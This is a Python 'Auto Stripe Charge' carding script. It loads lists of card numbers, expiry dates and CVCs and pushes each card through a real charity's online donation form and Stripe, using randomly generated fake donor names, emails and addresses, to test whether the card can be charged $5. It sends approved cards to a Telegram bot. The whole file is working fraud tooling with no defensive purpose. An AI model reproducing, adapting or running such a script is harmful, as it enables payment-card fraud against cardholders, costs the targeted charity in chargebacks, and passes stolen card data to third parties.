import requests,random,string,bs4,base64
from bs4 import *
import time,uuid,json,re
import user_agent
import requests
import re
import time
import random
import re,json
import string
import base64
from bs4 import BeautifulSoup
import user_agent
import pyfiglet
import os
import webbrowser
import time
import email
import threading
from telebot import types
import requests, random, os, pickle, time, re
from bs4 import BeautifulSoup
from colorama import Fore
from getuseragent import UserAgent
email = ''.join(random.choices(string.ascii_lowercase, k=6)) + "@gmail.com"
O =  '\033[1;31m' 
Z =  '\033[1;37m' 
F = '\033[1;32m' 
B = '\033[2;36m' 
X = '\033[1;33m' 
C = '\033[2;35m' 
from cfonts import render  
output = render('FTX', colors=['white', 'red'], align='center')
print(output)
print(X+'________________________________________________')
print(Z+'''\nAuto Stripe Charge Donate 5$ | Dev: @Mast4rcard''')
print(X+'________________________________________________')
file = input(B+'YOUR FILE CC NAME : ')
tokbot = input('BOT TOKEN(Optinal) : ')
idbot = input('ID(optinal): ')
file=open(file,"+r")
start_num = 0
for P in file.readlines():
	start_num += 1
	n = P.split('|')[0]
	mm=P.split('|')[1]
	yy=P.split('|')[2][-2:]
	cvc=P.split('|')[3].replace('\n', '')
	P=P.replace('\n', '')		

	r=requests.session()
	import requests,user_agent
	user = user_agent.generate_user_agent()
	
	import random
	
	def generate_full_name():
	    first_names = ["Ahmed", "Mohamed", "Fatima", "Zainab", "Sarah", "Omar", "Layla", "Youssef", "Nour", 
	                   "Hannah", "Yara", "Khaln"
	                   "ed", "Sara", "Lina", "Nada", "Hassan",
	                   "Amina", "Rania", "Hussein", "Maha", "Tarek", "Laila", "Abdul", "Hana", "Mustafa",
	                   "Leila", "Kareem", "Hala", "Karim", "Nabil", "Samir", "Habiba", "Dina", "Youssef", "Rasha",
	                   "Majid", "Nabil", "Nadia", "Sami", "Samar", "Amal", "Iman", "Tamer", "Fadi", "Ghada",
	                   "Ali", "Yasmin", "Hassan", "Nadia", "Farah", "Khalid", "Mona", "Rami", "Aisha", "Omar",
	                   "Eman", "Salma", "Yahya", "Yara", "Husam", "Diana", "Khaled", "Noura", "Rami", "Dalia",
	                   "Khalil", "Laila", "Hassan", "Sara", "Hamza", "Amina", "Waleed", "Samar", "Ziad", "Reem",
	                   "Yasser", "Lina", "Mazen", "Rana", "Tariq", "Maha", "Nasser", "Maya", "Raed", "Safia",
	                   "Nizar", "Rawan", "Tamer", "Hala", "Majid", "Rasha", "Maher", "Heba", "Khaled", "Sally"] 
	    last_names = ["Khalil", "Abdullah", "Alwan", "Shammari", "Maliki", "Smith", "Johnson", "Williams", "Jones", "Brown",
	                   "Garcia", "Martinez", "Lopez", "Gonzalez", "Rodriguez", "Walker", "Young", "White",
	                   "Ahmed", "Chen", "Singh", "Nguyen", "Wong", "Gupta", "Kumar",
	                   "Gomez", "Lopez", "Hernandez", "Gonzalez", "Perez", "Sanchez", "Ramirez", "Torres", "Flores", "Rivera",
	                   "Silva", "Reyes", "Alvarez", "Ruiz", "Fernandez", "Valdez", "Ramos", "Castillo", "Vazquez", "Mendoza",
	                   "Bennett", "Bell", "Brooks", "Cook", "Cooper", "Clark", "Evans", "Foster", "Gray", "Howard",
	                   "Hughes", "Kelly", "King", "Lewis", "Morris", "Nelson", "Perry", "Powell", "Reed", "Russell",
	                   "Scott", "Stewart", "Taylor", "Turner", "Ward", "Watson", "Webb", "White", "Young"]
	    
	    full_name = random.choice(first_names) + " " + random.choice(last_names)
	    first_name, last_name = full_name.split()
	    return first_name, last_name
	def generate_address():
	    cities = ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix", "Philadelphia", "San Antonio", "San Diego", "Dallas", "San Jose"]
	    states = ["NY", "CA", "IL", "TX", "AZ", "PA", "TX", "CA", "TX", "CA"]
	    streets = ["Main St", "Park Ave", "Oak St", "Cedar St", "Maple Ave", "Elm St", "Washington St", "Lake St", "Hill St", "Maple St"]
	    zip_codes = ["10001", "90001", "60601", "77001", "85001", "19101", "78201", "92101", "75201", "95101"]
	
	    city = random.choice(cities)
	    state = states[cities.index(city)]
	    street_address = str(random.randint(1, 999)) + " " + random.choice(streets)
	    zip_code = zip_codes[states.index(state)]
	
	    return city, state, street_address, zip_code
	
	first_name, last_name = generate_full_name()
	city, state, street_address, zip_code = generate_address()
	def generate_random_account():
		name = ''.join(random.choices(string.ascii_lowercase, k=20))
		number = ''.join(random.choices(string.digits, k=4))
		return f"{name}{number}@gmail.com"
	acc = (generate_random_account())
	def num():
		number = ''.join(random.choices(string.digits, k=7))
		return f"303{number}"
	num = (num())
	r = requests.session()
	ftx = {
	    'Upgrade-Insecure-Requests': '1',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
	    'X-Chrome-offline': 'persist=0 reason=error',
	    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = r.get('https://ourkidsatheart.com/donate-now-austin-chapter/', headers=ftx)
	resp = response.text
	formid = re.search(r'name="give-form-id" value="(.*?)"', resp).group(1)
	prefix = re.search(r'name="give-form-id-prefix" value="(.*?)"', resp).group(1)
	hash = re.search(r'name="give-form-hash" value="(.*?)"', resp).group(1)
	register = re.search(r'name="give-form-user-register-hash" value="(.*?)"', resp).group(1)
	acct = re.search(r'data-account="(.*?)"', resp).group(1)
	pk_live = re.search(r'data-publishable-key="(.*?)"', resp).group(1)
	spamkey = re.search(r'ZeroSpamDavidWalsh\s*=\s*\{.*?"key"\s*:\s*"([^"]+)"',resp,re.DOTALL).group(1)
	ftx2 = {
	    'authority': 'ourkidsatheart.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'cache-control': 'max-age=0',
	    'referer': 'https://ourkidsatheart.com/donate-now-austin-chapter/',
	    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'document',
	    'sec-fetch-mode': 'navigate',
	    'sec-fetch-site': 'same-origin',
	    'sec-fetch-user': '?1',
	    'upgrade-insecure-requests': '1',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
	}
	
	params = {
	    'form-id': formid,
	    'payment-mode': 'stripe',
	    'level-id': 'custom',
	    'custom-amount': '5.00',
	}
	
	response = r.get('https://ourkidsatheart.com/donate-now-austin-chapter/', params=params, headers=ftx2)
	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
	}
	
	data = f'type=card&billing_details[name]={first_name}+{last_name}&billing_details[email]={email}&billing_details[address][line1]=New+york+new+states+1000&billing_details[address][line2]=&billing_details[address][city]=New+york&billing_details[address][state]=NY&billing_details[address][postal_code]=10080&billing_details[address][country]=US&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&guid=beb24868-9013-41ea-9964-7917dbbc35582418cf&muid=307eae68-897f-4b10-ad9a-a0b69db88a781bf452&sid=d463b80e-aa03-4183-a9c2-48c200d5cf991f3b50&payment_user_agent=stripe.js%2F148043f9d7%3B+stripe-js-v3%2F148043f9d7%3B+split-card-element&referrer=https%3A%2F%2Fourkidsatheart.com&time_on_page=1303230&client_attribution_metadata[client_session_id]=b8f4873e-8566-413e-b9f5-9c0340ab81e9&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=split-card-element&client_attribution_metadata[merchant_integration_version]=2017&key={pk_live}&_stripe_account={acct}'
	response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	id = response.json()['id']
	ftx3 = {
	    'authority': 'ourkidsatheart.com',
	    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
	    'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
	    'cache-control': 'max-age=0',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://ourkidsatheart.com',
	    'referer': 'https://ourkidsatheart.com/donate-now-austin-chapter/',
	    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'document',
	    'sec-fetch-mode': 'navigate',
	    'sec-fetch-site': 'same-origin',
	    'sec-fetch-user': '?1',
	    'upgrade-insecure-requests': '1',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
	}
	params = {
	    'payment-mode': 'stripe',
	    'form-id': formid,
	}
	data = {
	    'give-honeypot': '',
	    'give-form-id-prefix': prefix,
	    'give-form-id': formid,
	    'give-form-title': 'Donate - Austin',
	    'give-current-url': 'https://ourkidsatheart.com/donate-now-austin-chapter/',
	    'give-form-url': 'https://ourkidsatheart.com/donate-now-austin-chapter/',
	    'give-form-minimum': '5.00',
	    'give-form-maximum': '999999.99',
	    'give-form-hash': hash,
	    'give-price-id': 'custom',
	    'give-recurring-logged-in-only': '',
	    'give-logged-in-only': '1',
	    '_give_is_donation_recurring': '0',
	    'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
	    'give-amount': '5.00',
	    'give-recurring-period-donors-choice': 'day',
	    'give_referral': first_name,
	    'give_stripe_payment_method': id,
	    'payment-mode': 'stripe',
	    'give_first': first_name,
	    'give_last': last_name,
	    'give_email': email,
	    'give-form-user-register-hash': register,
	    'give-purchase-var': 'needs-to-register',
	    'card_name': first_name,
	    'billing_country': 'US',
	    'card_address': 'New york new states 1000',
	    'card_address_2': '',
	    'card_city': 'New york',
	    'card_state': 'NY',
	    'card_zip': '10080',
	    'give_action': 'purchase',
	    'give-gateway': 'stripe',
	    '71MzG': '',
	    'zerospam_david_walsh_key': spamkey,
	}
	
	r4 = r.post(
	    'https://ourkidsatheart.com/donate-now-austin-chapter/',
	    params=params,
	    headers=headers,
	    data=data,
	)
	response_text= r4.text
	if 'Thank you for your donation' in r4.text or 'Thank you' in r4.text or 'Successfully' in r4.text:
		print(F+f'[{start_num}]', P, '|', 'Charge 5.00$✅')
		requests.post(f"https://api.telegram.org/bot{tokbot}/sendMessage?chat_id={idbot}&parse_mode=HTML&text=Stripe Charge Donate 5$ ✅\n━━━━━━━━━━━━━━━━           \n[↯] 𝗖𝗖  ⇾ <code>{P}</code>\n[↯] 𝗚𝗮𝘁𝗲 ⇾ Stripe Charge 5$ \n[↯] 𝗦𝘁𝗮𝘁𝘂𝘀 ⇾ APPROVED ✅ \n[↯] 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 ⇾ CHARGED 🟢\n━━━━━━━━━━━━━━━━\n[↯] 𝗕𝗼𝘁 𝗕𝘆 ⇾@Mast4rcard")
	elif 'requires_action' in r4.text:
		print(O+f'[{start_num}]', P, '|', 'requires_action')
	else:
		rezp = re.search(r'<strong>Error</strong>:\s*(.*?)</p>', response_text, re.DOTALL).group(1)
		print(O + f'[{start_num}]', P, '|', rezp)
		time.sleep(5)